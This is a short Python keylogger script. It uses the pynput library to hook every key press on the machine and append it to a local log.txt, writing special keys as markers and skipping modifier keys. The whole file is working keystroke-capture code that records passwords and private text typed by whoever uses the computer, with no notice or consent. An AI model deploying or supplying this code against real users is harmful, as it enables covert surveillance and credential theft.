from pynput import keyboard

IGNORE = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}


def on_press(Key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(Key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if Key == keyboard.Key.space:
                f.write(" ")
            elif Key == keyboard.Key.enter:
                f.write("\n")
            elif Key == keyboard.Key.tab:
                f.write("\t")
            elif Key == keyboard.Key.backspace:
                f.write(" ")
            elif Key == keyboard.Key.esc:
                f.write("[ESC]")
            elif Key in IGNORE:
                pass
            else:
                f.write(f"[{Key}]")


with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
